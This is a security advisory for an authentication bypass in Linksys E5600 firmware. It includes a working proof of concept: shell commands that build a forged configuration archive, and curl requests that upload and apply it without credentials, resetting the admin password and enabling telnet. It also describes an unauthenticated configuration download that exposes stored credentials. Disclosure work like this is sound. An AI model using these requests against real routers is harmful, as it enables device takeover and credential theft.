# [CVE-TBD] Linksys E5600 1.1.0.26 Improper Authentication (CWE-287)

## VulDB Submission Fields

- Vendor: Linksys
- Product: E5600
- Version or Commit: 1.1.0.26
- Vulnerability: Improper Authentication (CWE-287)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/linksys-e5600/01-session-exception-path-auth-bypass
- Description:

```
An improper authentication vulnerability was discovered in Linksys E5600 firmware v1.1.0.26. The session plugin of the embedded lighttpd decides whether a request needs authentication by checking whether the request path contains one of the strings in session.uri-to-check (".html", ".cgi", "/API"), and then lets it through unauthenticated if the same path also contains one of the strings in session.exception-uri ("login.html", "login.cgi", "login_s.cgi", "crossecho.html", "fqc.cgi"), using plain substring matching in both directions. Because lighttpd dispatches CGI requests by matching the path prefix, an unauthenticated client can reach any protected CGI by appending an exception string to its path, for example POST /cgi-bin/upload_config.cgi/login.html and POST /cgi-bin/upgrade_config.cgi/login.html, which are served to the CGI handler while the session plugin treats them as login pages. This yields unauthenticated arbitrary configuration restore: upload_config.cgi stores the attacker-supplied archive and upgrade_config.cgi runs restore-config.sh, which verifies only an attacker-supplied MD5 file inside the archive before copying the contained conf.dat over the device configuration and requesting a reboot, so the attacker sets the administrator password and enables telnet without knowing any credential (verified: the applied configuration contains the attacker's password and telnet_enable=1). The same bypass reaches /cgi-bin/backup_config.cgi/login.html, which returns the device configuration archive, exposing administrator and wireless credentials. Reproduction: POST a tar.gz containing conf.dat and a matching conf.md5sum to /cgi-bin/upload_config.cgi/login.html, then POST to /cgi-bin/upgrade_config.cgi/login.html; both return {"result":"success","code":"0"} with no cookie or credential, whereas the same requests without the appended string are rejected by the session plugin. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

# CVE-TBD: Linksys E5600 Unauthenticated Configuration Restore and Download via Session Exception Substring Bypass

## Summary

The web management stack of the Linksys E5600 (firmware 1.1.0.26) protects `.cgi`, `.html` and
`/API` requests with `mod_session.so`. The plugin selects the exception list by substring matching
and then compares each exception entry against the request path with `strstr()` in both directions.
Appending an exception string to the path of any protected CGI therefore satisfies "this is an
exception URI" while lighttpd still dispatches the request to that CGI by its path prefix.

Two protected CGIs turn this into full compromise:

- `upload_config.cgi` + `upgrade_config.cgi` implement configuration restore.
  `upgrade_config.cgi` runs `/usr/sbin/restore-config.sh`, which unpacks the uploaded archive,
  compares `md5sum /tmp/conf.dat` against the **attacker-supplied** `/tmp/conf.md5sum` from the same
  archive, and on a match copies the archive's `conf.dat` over the device configuration store before
  requesting a reboot. There is no signature and no device-specific secret in the check.
- `backup_config.cgi` runs `/usr/sbin/backup-config.sh`, which tars the device configuration
  (`conf.dat` plus its MD5) and returns it with
  `Content-Disposition: attachment;filename=config.bin`.

## Affected Product

- Vendor: Linksys
- Product: E5600
- Firmware: 1.1.0.26 (latest release line at the time of research; product is end-of-life)

## Vulnerability Details

### The authentication decision (mod_session.so, `sub_29A4`)

```
/* uri-to-check: does the path need a session? */
strstr(request_path, ".html") || strstr(request_path, ".cgi") || strstr(request_path, "/API")

/* exception list: is it exempt? */
for each entry in session.exception-uri:
    if (strstr(request_path, entry))  -> check_session = 0; return 0;  /* allowed */
```

Both tests are substring tests over the raw path, and the exception test wins.

### Reaching a protected CGI

lighttpd resolves `/cgi-bin/<name>.cgi` by prefix, so

```
/cgi-bin/upgrade_config.cgi/login.html
```

is handled by `upgrade_config.cgi` while the plugin sees `login.html` and skips authentication.
The `/API` FastCGI backend is *not* affected: its exception entries do not contain the full path,
so the substring test fails there (a control that shows the plugin is order-sensitive).

### Configuration restore without authentication

```
POST /cgi-bin/upload_config.cgi/login.html      (multipart)  -> /tmp/config.bin written
POST /cgi-bin/upgrade_config.cgi/login.html     (any body)   -> restore-config.sh runs
```

`restore-config.sh`:

```sh
tar -zxvf $path -C /tmp
if [ -f /tmp/conf.dat ] && [ -f /tmp/conf.md5sum ]; then
    gmd5=`cat /tmp/conf.md5sum`
    fmd5=`md5sum /tmp/conf.dat`
    if [ "$fmd5" == "$gmd5" ]; then
        cp -f /tmp/conf.dat /tmp/gdata/conf.dat
        rcConf start sysreboot
        rcConf run
```

The comparison string is built from the archive, so the attacker chooses both sides.

## Proof of Concept

`poc.py` (non-destructive by default):

```
python3 poc.py <router-ip> --check            # probe the bypass, change nothing
python3 poc.py <router-ip> --download out.bin # fetch the device configuration
python3 poc.py <router-ip> --restore          # apply an attacker configuration
```

Manual equivalent:

```
# 1. build an archive whose conf.md5sum matches its own conf.dat
printf 'AccountT0_name=admin\nAccountT0_username=admin\nAccountT0_password=PwnedByAttacker!\ntelnet_enable=1\n' > conf.dat
md5sum conf.dat | awk '{print $1"  /tmp/conf.dat"}' > conf.md5sum
tar -czf atk.tar.gz conf.dat conf.md5sum

# 2. upload and apply with NO cookie and NO credentials
curl --path-as-is -F "file=@atk.tar.gz;filename=config.bin" \
     http://<router>/cgi-bin/upload_config.cgi/login.html
curl --path-as-is -d '{}' http://<router>/cgi-bin/upgrade_config.cgi/login.html
```

### Observed results (isolated rehosted firmware)

| Step | Request | Result |
|---|---|---|
| A | `POST /cgi-bin/upload_config.cgi` (no bypass) | refused by the session plugin (55-byte redirect body) |
| B | `POST /cgi-bin/upload_config.cgi/login.html`, no cookie | `{"result":"success","code":"0","msg":""}`; `/tmp/config.bin` = 243 bytes = the attacker archive |
| C | `POST /cgi-bin/upgrade_config.cgi/login.html`, no cookie | `{"result":"success","code":"0","msg":""}` with `restore-config.sh` verbose output `conf.dat` / `conf.md5sum` (the archive was unpacked) |
| D | device configuration after C | `AccountT0_name=admin AccountT0_username=admin AccountT0_password=PwnedByAttacker! telnet_enable=1` |

Configuration download (same root cause):

```
POST /cgi-bin/backup_config.cgi/login.html   (no cookie) -> HTTP 200
    Content-Disposition: attachment;filename=config.bin
    Content-Type: application/octet-stream
```

The plain path returns the session plugin's rejection body; the appended-string path returns the
CGI's own `Content-Disposition` header, i.e. the CGI executed without authentication. The archive
generation itself was verified directly: `backup-config.sh` produces a 238-byte tar.gz containing
`conf.dat` (117 bytes, including the stored administrator password) and `conf.md5sum`.

Control: `POST /cgi-bin/upgrade_config.cgi` without the appended string is rejected with the
session plugin's timeout body, and `POST /API/info/login.html` is also rejected because the `/API`
exception comparison requires the full path.

## Impact

- Unauthenticated attacker sets the device administrator password, enables the hidden telnet
  service, and can rewrite any configuration object (WAN/LAN, firewall, port forwarding, WiFi).
- Unauthenticated download of the device configuration exposes administrator and wireless
  credentials.
- Combined with the shipped Lua command injections or the telnet service, this reaches root
  command execution without any credential.

## CVSS 3.1

`AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **8.8**
(adjacent network, no privileges, no user interaction; confidentiality and integrity high because
the configuration store is both readable and writable, including credentials and service enablement.)

## CWE

- CWE-287: Improper Authentication
- CWE-306: Missing Authentication for Critical Function
- CWE-200: Exposure of Sensitive Information (configuration download)

## Related CVEs / Novelty Analysis

- CVE-2026-121615 (mesh_login.cgi empty-credential fallback), CVE-2026-121616/121617 (overflows),
  CVE-2026-121618 (fqc.cgi disclosure): different components and mechanisms.
- CVE-2024-33789 / CVE-2025-292xx / CVE-2025-454xx: command injection inside the Lua API; used here
  only as a downstream sink, not as the defect.
- The exception-URI handling of this firmware family has not been reported before (searches for the
  exception strings, `mod_session` and configuration restore on this product returned nothing).

## Suggested Remediation

- Match exception URIs against the exact request path (`buffer_is_equal_string`), not with
  substring search, and normalise the path before dispatch.
- Require a real administrator session for every configuration operation.
- Verify a device-specific signature over restored configuration archives; never trust a checksum
  contained in the archive.
- Do not return the configuration blob without re-authentication.

## Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested
(`CVE-TBD`). This directory is the public advisory.

## Proof of Concept

See `poc.py` in this directory.
